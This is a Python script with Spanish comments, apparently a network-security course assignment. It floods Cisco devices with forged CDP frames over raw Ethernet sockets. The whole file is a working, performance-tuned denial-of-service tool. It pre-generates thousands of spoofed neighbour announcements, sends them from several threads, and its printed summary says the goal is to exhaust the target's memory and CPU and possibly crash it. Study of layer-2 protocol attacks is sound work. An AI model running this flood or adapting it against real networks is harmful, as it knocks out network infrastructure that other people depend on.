#!/usr/bin/env python3
# =============================================================================
# CDP Flood - Ataque DoS mediante Cisco Discovery Protocol (OPTIMIZADO)
# =============================================================================
# Autor     : Junior Javier Santos Perez
# Matricula : 2024-1599
# Curso     : Seguridad en Redes
# Descripcion: Script optimizado que realiza un ataque DoS contra dispositivos
#              Cisco inundando el protocolo CDP con miles de paquetes falsos.
#
# Optimizaciones aplicadas:
#   1. Socket crudo (AF_PACKET) en vez de sendp() → elimina overhead de Scapy
#   2. Pool de frames pre-generados en bytes → no construye en cada iteración
#   3. Múltiples hilos de envío en paralelo → aprovecha todos los núcleos
#   4. bytearray para construir frames → más rápido que concatenar bytes
#
# Red      : 10.0.99.0/24
# Interfaz : eth0
# =============================================================================

import socket
import struct
import random
import string
import os
import sys
import time
import argparse
import threading


# =============================================================================
# CONFIGURACIÓN
# =============================================================================
INTERFAZ        = "eth0"
POOL_SIZE       = 2000       # Frames pre-generados en memoria
HILOS           = 4          # Hilos de envío paralelos
CDP_MULTICAST   = b'\x01\x00\x0c\xcc\xcc\xcc'
CDP_TTL         = 180

PERFILES = {
    "baja":   {"pool": 500,  "hilos": 1},
    "media":  {"pool": 1000, "hilos": 2},
    "alta":   {"pool": 2000, "hilos": 4},
    "maxima": {"pool": 5000, "hilos": 8},
}

PLATAFORMAS = [
    b"Cisco IOS Software, Version 15.2",
    b"Cisco IOS Software, Version 12.4",
    b"Cisco IOS Software, Version 16.9",
    b"Cisco Catalyst 2960",
    b"Cisco Catalyst 3750",
    b"Cisco Catalyst 4500",
    b"Cisco ASR 1001",
    b"Cisco ISR 4331",
]

CAPABILITIES = [0x0001, 0x0002, 0x0004, 0x0008, 0x0010, 0x0028]


# =============================================================================
# ESTADO
# =============================================================================
stats = {
    "enviados": 0,
    "inicio":   0,
    "corriendo": True,
}
lock = threading.Lock()


# =============================================================================
# CONSTRUCCIÓN DE FRAMES EN BYTES CRUDOS
# =============================================================================

def rand_mac_bytes():
    """Genera 6 bytes de MAC aleatoria."""
    return bytes([random.randint(0, 255) for _ in range(6)])


def tlv(tipo, valor):
    """TLV CDP: [type:2][length:2][value:N]. Length incluye los 4 bytes del header."""
    return struct.pack("!HH", tipo, 4 + len(valor)) + valor


def checksum_cdp(datos):
    """Checksum complemento a uno de 16 bits."""
    if len(datos) % 2:
        datos += b'\x00'
    s = 0
    for i in range(0, len(datos), 2):
        s += (datos[i] << 8) + datos[i+1]
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def construir_frame_bytes():
    """
    Construye un frame CDP completo en bytes crudos sin usar Scapy.
    Estructura: [Ethernet 14B][LLC 3B][SNAP 5B][CDP payload]

    Retorna:
        bytes: Frame completo listo para enviar por socket crudo.
    """
    mac_src    = rand_mac_bytes()
    nombre     = (''.join(random.choices(string.ascii_uppercase, k=4))).encode()
    ip_bytes   = bytes([random.randint(1,254) for _ in range(4)])
    plataforma = random.choice(PLATAFORMAS)
    puerto     = f"GigabitEthernet0/{random.randint(0,48)}".encode()
    capability = random.choice(CAPABILITIES)

    # ── TLVs CDP ──────────────────────────────────────────────────────
    tlvs = (
        tlv(0x0001, nombre) +
        tlv(0x0002, struct.pack("!I",1) + struct.pack("!BB",1,1) + b'\xcc' + struct.pack("!H",4) + ip_bytes) +
        tlv(0x0003, puerto) +
        tlv(0x0004, struct.pack("!I", capability)) +
        tlv(0x0005, plataforma) +
        tlv(0x0006, plataforma[:20])
    )

    # ── Cabecera CDP con checksum ──────────────────────────────────────
    header_sin_cs = struct.pack("!BBH", 2, CDP_TTL, 0)
    cs = checksum_cdp(header_sin_cs + tlvs)
    cdp_payload = struct.pack("!BBH", 2, CDP_TTL, cs) + tlvs

    # ── LLC + SNAP ────────────────────────────────────────────────────
    llc_snap = (
        b'\xaa\xaa\x03'         # LLC: DSAP=0xAA, SSAP=0xAA, ctrl=0x03
        b'\x00\x00\x0c'         # SNAP OUI: Cisco
        b'\x20\x00'             # SNAP Code: CDP
    )

    payload = llc_snap + cdp_payload

    # ── Ethernet header ───────────────────────────────────────────────
    # [dst:6][src:6][length:2] — usa longitud (802.3), no EtherType
    eth_header = CDP_MULTICAST + mac_src + struct.pack("!H", len(payload))

    return eth_header + payload


def generar_pool(size):
    """Pre-genera un pool de frames CDP en bytes para envío rápido."""
    print(f"[*] Pre-generando pool de {size:,} frames CDP...", end="", flush=True)
    pool = [construir_frame_bytes() for _ in range(size)]
    print(" listo.")
    return pool


# =============================================================================
# ENVÍO POR SOCKET CRUDO (sin Scapy)
# =============================================================================

def hilo_envio(interfaz, pool, hilo_id):
    """
    Hilo de envío: abre un socket AF_PACKET y envía frames del pool
    en bucle continuo hasta que stats['corriendo'] sea False.

    AF_PACKET permite enviar frames Ethernet crudos directamente
    al kernel, sin el overhead de Scapy ni la pila TCP/IP.

    Parametros:
        interfaz (str) : Interfaz de red.
        pool     (list): Lista de frames en bytes pre-generados.
        hilo_id  (int) : Identificador del hilo (para debug).
    """
    try:
        # AF_PACKET = socket de capa 2 (Ethernet crudo)
        # SOCK_RAW  = acceso directo al frame completo
        # ETH_P_ALL = captura/envía cualquier protocolo Ethernet
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        sock.bind((interfaz, 0))
    except Exception as e:
        print(f"\n[ERROR] Hilo {hilo_id} no pudo abrir socket: {e}")
        return

    pool_size = len(pool)
    idx       = hilo_id  # Cada hilo empieza en un índice diferente del pool
    enviados  = 0

    while stats["corriendo"]:
        try:
            sock.send(pool[idx % pool_size])
            idx      += 1
            enviados += 1

            # Actualizar contador global cada 100 paquetes
            # (evita lock contention en cada paquete)
            if enviados % 100 == 0:
                with lock:
                    stats["enviados"] += 100

        except Exception:
            break

    # Contabilizar los últimos paquetes no contados aún
    resto = enviados % 100
    if resto:
        with lock:
            stats["enviados"] += resto

    sock.close()


# =============================================================================
# HILO DE ESTADÍSTICAS
# =============================================================================

def hilo_estadisticas():
    """Muestra estadísticas en tiempo real cada segundo."""
    anterior = 0
    while stats["corriendo"]:
        time.sleep(1)
        actual = stats["enviados"]
        pps    = actual - anterior
        anterior = actual

        t  = time.time() - stats["inicio"]
        mm = int(t // 60)
        ss = int(t % 60)

        print(
            f"\r[+] Frames: {actual:>10,} | "
            f"Velocidad: {pps:>7,} pps | "
            f"Tiempo: {mm:02d}:{ss:02d}  ",
            end="", flush=True
        )


# =============================================================================
# RESUMEN FINAL
# =============================================================================

def mostrar_resumen(num_hilos, pool_size):
    t_total  = time.time() - stats["inicio"]
    pps_prom = int(stats["enviados"] / t_total) if t_total > 0 else 0

    print("\n\n" + "=" * 60)
    print("   RESUMEN DEL ATAQUE")
    print("=" * 60)
    print(f"  CDP frames enviados   : {stats['enviados']:,}")
    print(f"  Vecinos falsos creados: {stats['enviados']:,}")
    print(f"  Tiempo total          : {t_total:.1f}s")
    print(f"  Velocidad promedio    : {pps_prom:,} pps")
    print(f"  Hilos de envío        : {num_hilos}")
    print(f"  Pool de frames        : {pool_size:,}")
    print("=" * 60)
    print("  Efecto esperado en el dispositivo Cisco:")
    print("  → Tabla CDP saturada con vecinos falsos")
    print("  → Memoria RAM del dispositivo agotada")
    print("  → CPU elevada procesando paquetes CDP")
    print("  → Posible crash o reinicio del dispositivo")
    print("=" * 60)


# =============================================================================
# ORQUESTADOR PRINCIPAL
# =============================================================================

def ejecutar_ataque(interfaz, pool_size, num_hilos):
    """
    Orquesta el ataque:
    1. Pre-genera el pool de frames
    2. Lanza los hilos de envío en paralelo
    3. Lanza el hilo de estadísticas
    4. Espera Ctrl+C para detener todo
    """
    print("=" * 60)
    print("   CDP FLOOD — DoS ATTACK  (OPTIMIZADO)")
    print("   Autor    : Junior Javier Santos Perez")
    print("   Matricula: 2024-1599")
    print("=" * 60)
    print(f"  Interfaz      : {interfaz}")
    print(f"  MAC destino   : 01:00:0c:cc:cc:cc (CDP multicast)")
    print(f"  Pool frames   : {pool_size:,}")
    print(f"  Hilos envío   : {num_hilos}")
    print(f"  Método        : AF_PACKET socket crudo (sin Scapy)")
    print("=" * 60)

    # Pre-generar pool de frames
    pool = generar_pool(pool_size)

    stats["inicio"]   = time.time()
    stats["corriendo"] = True

    print("[*] Iniciando ataque... Presiona Ctrl+C para detener.\n")

    # Lanzar hilos de envío
    hilos = []
    for i in range(num_hilos):
        h = threading.Thread(target=hilo_envio, args=(interfaz, pool, i), daemon=True)
        h.start()
        hilos.append(h)

    # Lanzar hilo de estadísticas
    h_stats = threading.Thread(target=hilo_estadisticas, daemon=True)
    h_stats.start()

    try:
        while True:
            time.sleep(0.1)
    except KeyboardInterrupt:
        stats["corriendo"] = False
        time.sleep(1.2)   # Dar tiempo a los hilos para terminar
        mostrar_resumen(num_hilos, pool_size)
        print("[*] Ataque finalizado.")
        print("=" * 60)


# =============================================================================
# PUNTO DE ENTRADA
# =============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="CDP Flood DoS (Optimizado) — Junior Javier Santos Perez (2024-1599)"
    )
    parser.add_argument("-i", "--interfaz",  default=INTERFAZ,   help=f"Interfaz de red (default: {INTERFAZ})")
    parser.add_argument("-p", "--pool",      type=int, default=POOL_SIZE, help=f"Tamaño del pool de frames (default: {POOL_SIZE})")
    parser.add_argument("-n", "--hilos",     type=int, default=HILOS,     help=f"Número de hilos de envío (default: {HILOS})")
    parser.add_argument("-v", "--velocidad", choices=PERFILES.keys(), default=None, help="Perfil: baja | media | alta | maxima")
    args = parser.parse_args()

    if args.velocidad:
        p = PERFILES[args.velocidad]
        args.pool  = p["pool"]
        args.hilos = p["hilos"]
        print(f"[*] Perfil: {args.velocidad} (pool={args.pool:,}, hilos={args.hilos})")

    if os.geteuid() != 0:
        print("[ERROR] Ejecuta con: sudo python3 cdp_flood.py")
        sys.exit(1)

    ejecutar_ataque(args.interfaz, args.pool, args.hilos)


if __name__ == "__main__":
    main()
